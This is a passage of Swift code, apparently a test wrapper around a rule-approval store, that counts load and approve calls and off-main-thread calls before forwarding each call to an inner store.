
    var stored: Set<RuleFingerprint> { inner.stored }
    var writeFailure: String? {
        get { inner.writeFailure }
        set { inner.writeFailure = newValue }
    }

    private func note() {
        let offMain = !Thread.isMainThread
        lock.withLock { if offMain { _offMainCalls += 1 } }
    }

    func load() -> RuleApprovals {
        note()
        lock.withLock { _loads += 1 }
        return inner.load()
    }

    func approve(_ fingerprint: RuleFingerprint) throws {
        note()
        lock.withLock { _approveCalls += 1 }
        try inner.approve(fingerprint)
    }

    func revoke(_ fingerprint: RuleFingerprint) throws {
        note()
        try inner.revoke(fingerprint)
    }
}
